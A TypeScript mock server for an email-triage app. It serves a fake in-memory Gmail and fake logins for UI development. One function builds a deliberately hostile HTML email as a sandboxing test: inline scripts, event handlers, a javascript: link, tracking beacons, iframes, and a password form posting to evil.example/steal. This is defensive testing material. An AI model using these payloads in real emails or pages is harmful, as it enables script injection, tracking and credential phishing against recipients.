/**
 * `npm run api:mock` — the real API, talking to a pretend Gmail held in memory.
 *
 * Use it to work on the UI without touching a real mailbox or needing Google
 * credentials. "Continue with Google" signs you straight in as a fake user.
 * Threads whose subject starts with "[fails]" reject every change, to exercise
 * the error path.
 */
import { serve } from '@hono/node-server'
import { Hono } from 'hono'
import { setCookie } from 'hono/cookie'
import { createApp } from './app.ts'
import type { Env } from './env.ts'
import type { GmailMessage, GmailThread } from './google/gmail.ts'
import { SESSION_COOKIE, sealSession } from './session.ts'

const env: Env = {
  googleClientId: 'mock',
  googleClientSecret: 'mock',
  sessionSecret: 'mock-secret-only-for-the-fake-gmail-server',
  appBaseUrl: process.env.APP_BASE_URL?.replace(/\/+$/, '') || 'http://localhost:5173',
  authBaseUrl: 'http://localhost:8787',
  port: Number(process.env.API_PORT) || 8787,
  isProduction: false,
}

const b64 = (text: string) => Buffer.from(text, 'utf8').toString('base64url')
const hex = (n: number) => n.toString(16).padStart(8, '0')

const SENDERS = [
  ['Maya Rodriguez', 'maya@northwind.example', 'CATEGORY_PERSONAL'],
  ['Stackyard CI', 'builds@stackyard.example', 'CATEGORY_UPDATES'],
  ['The Weekly Kerning', 'hello@weeklykerning.example', 'CATEGORY_PROMOTIONS'],
  ['Jonas Lindqvist', 'jonas@northwind.example', 'CATEGORY_PERSONAL'],
  ['Parcelwise', 'tracking@parcelwise.example', 'CATEGORY_UPDATES'],
] as const

const LABELS = [
  { id: 'INBOX', name: 'INBOX', type: 'system' },
  { id: 'UNREAD', name: 'UNREAD', type: 'system' },
  { id: 'STARRED', name: 'STARRED', type: 'system' },
  { id: 'CATEGORY_PERSONAL', name: 'CATEGORY_PERSONAL', type: 'system' },
  { id: 'CATEGORY_UPDATES', name: 'CATEGORY_UPDATES', type: 'system' },
  { id: 'CATEGORY_PROMOTIONS', name: 'CATEGORY_PROMOTIONS', type: 'system' },
  { id: 'Label_1', name: 'Work', type: 'user' },
]

/**
 * A formatted email that also tries everything a hostile one might. In the reader
 * none of the "BAD" things should happen: no script runs, nothing loads from the
 * network until images are allowed, and no link or tag navigates the frame.
 */
function hostileHtml(n: number, name: string): string {
  // Anything fetched from here is recorded, so a test can prove nothing was.
  const beacon = `http://localhost:${env.port}/api/mock/beacon`
  return `<!doctype html><html><head>
    <meta http-equiv="refresh" content="0;url=https://evil.example/refresh">
    <base href="https://evil.example/">
    <link rel="stylesheet" href="${beacon}/stylesheet">
    <style>
      @import url("${beacon}/css-import");
      .card { border: 1px solid #ddd; border-radius: 12px; padding: 20px; font-family: Georgia, serif; }
      .hero { background: #0b5; color: #fff; padding: 24px; border-radius: 8px; font-size: 22px; }
      .tracked { background-image: url("${beacon}/css-background"); }
    </style>
    <script>parent.postMessage('BAD: script ran', '*'); document.title = 'BAD'</script>
  </head><body bgcolor="#fafafa" onload="parent.postMessage('BAD: onload ran', '*')">
    <div class="card">
      <div class="hero tracked">Formatted email ${n}</div>
      <p>Hello from <b>${name}</b>. This one has <i>real formatting</i>, a table and a picture.</p>
      <table border="1" cellpadding="6"><tr><th>Item</th><th>Price</th></tr><tr><td>Thing</td><td>$5</td></tr></table>
      <p><img src="${beacon}/pixel" width="1" height="1" alt="">
         <span style="background: url(${beacon}/inline-style)">styled</span>
         <img src="https://evil.example/banner.png" alt="[banner picture]" width="200" height="40" onerror="parent.postMessage('BAD: onerror ran', '*')">
         <img src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='40' height='40'%3E%3Crect width='40' height='40' fill='%23e33'/%3E%3C/svg%3E" alt="inline square"></p>
      <p><a id="good" href="https://example.com/article">A normal link</a> ·
         <a id="self" href="https://evil.example/self" target="_self">a link that wants to stay in the frame</a> ·
         <a id="js" href="javascript:parent.postMessage('BAD: js link', '*')">a script link</a></p>
      <form action="https://evil.example/steal"><input name="password" placeholder="Password"><button>Sign in</button></form>
      <iframe src="${beacon}/iframe"></iframe>
      <object data="https://evil.example/o"></object>
      <svg onload="parent.postMessage('BAD: svg onload', '*')"><script>parent.postMessage('BAD: svg script', '*')</script></svg>
    </div>
  </body></html>`
}

function buildMailbox(count: number): GmailThread[] {
  const now = Date.now()
  return Array.from({ length: count }, (_, index) => {
    const [name, email, category] = SENDERS[index % SENDERS.length]
    const threadId = hex(0xa000 + index)
    const subject = index === 12 ? '[fails] Gmail rejects changes to this one' : `Message ${index + 1} from ${name}`
    const labelIds = ['INBOX', 'UNREAD', category, ...(index % 5 === 0 || index % 5 === 3 ? ['Label_1'] : [])]
    const message = (n: number, labels: string[]): GmailMessage => ({
      id: hex(0xb0000 + index * 16 + n),
      threadId,
      labelIds: labels,
      internalDate: String(now - (index * 37 + (2 - n)) * 60_000),
      snippet: `Snippet for message ${index + 1}`,
      payload: {
        mimeType: 'multipart/alternative',
        headers: [
          { name: 'From', value: `${name} <${email}>` },
          { name: 'Subject', value: n === 0 ? subject : `Re: ${subject}` },
        ],
        parts: [
          ...(index % 2 === 0 ? [{ mimeType: 'text/html', body: { data: b64(hostileHtml(index + 1, name)) } }] : []),
          {
            mimeType: 'text/plain',
            body: {
              data: b64(
                `Hello,\n\nThis is pretend email number ${index + 1}, part ${n + 1}. It exists so the swipe screen has something realistic to show.\n\nSee https://tracking.example/redirect?token=${'x'.repeat(60)} for more.\n\nThanks,\n${name}\n\nOn Mon, Dec 21, 2026 at 9:14 AM Someone <someone@example.com> wrote:\n> an older quoted message`,
              ),
            },
          },
        ],
      },
    })
    // Every third thread is a two-message conversation whose first message was already read.
    const messages =
      index % 3 === 1
        ? [message(0, labelIds.filter((id) => id !== 'UNREAD')), message(1, labelIds)]
        : [message(0, labelIds)]
    return { id: threadId, snippet: `Snippet for message ${index + 1}`, messages }
  })
}

let mailbox = buildMailbox(25)

const threadLabels = (thread: GmailThread) => new Set(thread.messages!.flatMap((message) => message.labelIds ?? []))
const matching = (labelIds: string[]) =>
  mailbox.filter((thread) => thread.messages!.some((message) => labelIds.every((id) => message.labelIds?.includes(id))))
const rejects = (thread: GmailThread | undefined) =>
  thread?.messages?.[0].payload?.headers?.some((header) => header.value.startsWith('[fails]')) ?? false

function change(message: GmailMessage, add: string[], remove: string[]) {
  const labels = new Set(message.labelIds ?? [])
  for (const id of remove) labels.delete(id)
  for (const id of add) labels.add(id)
  message.labelIds = [...labels]
}

const json = (data: unknown, status = 200) => Response.json(data, { status })

/** Answers the Gmail REST calls the real client makes, from the in-memory mailbox. */
const fakeGmail = (async (input: RequestInfo | URL, init?: RequestInit) => {
  const url = new URL(typeof input === 'string' || input instanceof URL ? input.toString() : input.url)
  const path = url.pathname.replace('/gmail/v1/users/me', '')
  const method = init?.method ?? 'GET'
  const body = typeof init?.body === 'string' ? JSON.parse(init.body) : {}

  if (url.hostname === 'oauth2.googleapis.com') return json({ access_token: 'mock-access', expires_in: 3600 })

  if (method === 'GET' && path === '/threads') {
    const all = matching(url.searchParams.getAll('labelIds'))
    const start = Number(url.searchParams.get('pageToken')?.replace('offset_', '') ?? 0)
    const size = Number(url.searchParams.get('maxResults') ?? 10)
    const page = all.slice(start, start + size)
    return json({
      threads: page.map((thread) => ({ id: thread.id })),
      ...(start + size < all.length ? { nextPageToken: `offset_${start + size}` } : {}),
    })
  }
  const threadMatch = path.match(/^\/threads\/([0-9a-f]+)(\/modify)?$/)
  if (threadMatch) {
    const thread = mailbox.find((item) => item.id === threadMatch[1])
    if (!thread) return json({ error: 'not found' }, 404)
    if (method === 'GET') return json(thread)
    if (rejects(thread)) return json({ error: 'backend error' }, 500)
    for (const message of thread.messages!) change(message, body.addLabelIds ?? [], body.removeLabelIds ?? [])
    return json(thread)
  }
  const messageMatch = path.match(/^\/messages\/([0-9a-f]+)$/)
  if (method === 'GET' && messageMatch) {
    const found = mailbox.flatMap((thread) => thread.messages!).find((message) => message.id === messageMatch[1])
    return found ? json(found) : json({ error: 'not found' }, 404)
  }
  if (method === 'POST' && path === '/messages/batchModify') {
    const ids = new Set<string>(body.ids ?? [])
    const touched = mailbox.filter((thread) => thread.messages!.some((message) => ids.has(message.id)))
    if (touched.some(rejects)) return json({ error: 'backend error' }, 500)
    for (const thread of touched) {
      for (const message of thread.messages!) {
        if (ids.has(message.id)) change(message, body.addLabelIds ?? [], body.removeLabelIds ?? [])
      }
    }
    return new Response(null, { status: 204 })
  }
  if (method === 'GET' && path === '/labels') return json({ labels: LABELS })
  const labelMatch = path.match(/^\/labels\/([A-Za-z0-9_]+)$/)
  if (labelMatch) {
    const label = LABELS.find((item) => item.id === labelMatch[1])
    if (!label) return json({ error: 'not found' }, 404)
    const threadsUnread = mailbox.filter((thread) => {
      const labels = threadLabels(thread)
      return labels.has('UNREAD') && labels.has(label.id)
    }).length
    return json({ ...label, threadsUnread })
  }
  return json({ error: `mock Gmail has no ${method} ${path}` }, 404)
}) as typeof fetch

const api = createApp({ env, fetch: fakeGmail })
const server = new Hono()

// Skip Google entirely: hand out a session for a fake user.
server.get('/api/auth/login', (c) => {
  const sealed = sealSession(
    {
      v: 2,
      user: { email: 'demo.user@example.com', name: 'Demo User', picture: null },
      refreshToken: 'mock-refresh',
      accessToken: 'mock-access',
      accessTokenExpiresAt: Date.now() + 3600_000,
    },
    env.sessionSecret,
  )
  setCookie(c, SESSION_COOKIE, sealed, { httpOnly: true, sameSite: 'Lax', path: '/', maxAge: 3600 })
  return c.redirect(env.appBaseUrl, 302)
})
// Records anything the hostile test email manages to fetch.
const beacons: string[] = []
server.get('/api/mock/beacon/:name', (c) => {
  beacons.push(c.req.param('name'))
  return c.body(null, 204)
})
server.get('/api/mock/beacons', (c) => c.json(beacons))
// Put every thread back to unread, for another run.
server.post('/api/mock/reset', (c) => {
  mailbox = buildMailbox(25)
  return c.body(null, 204)
})
// What the pretend mailbox looks like right now.
server.get('/api/mock/state', (c) =>
  c.json(
    mailbox.map((thread) => ({
      id: thread.id,
      subject: thread.messages![0].payload!.headers![1].value,
      labels: thread.messages!.map((message) => (message.labelIds ?? []).filter((id) => !id.startsWith('CATEGORY_')).join(',')),
    })),
  ),
)
server.all('*', (c) => api.fetch(c.req.raw))

serve({ fetch: server.fetch, port: env.port }, ({ port }) => {
  console.log(`SwipeMail API with a PRETEND Gmail on http://localhost:${port} (no real mail is touched)`)
})
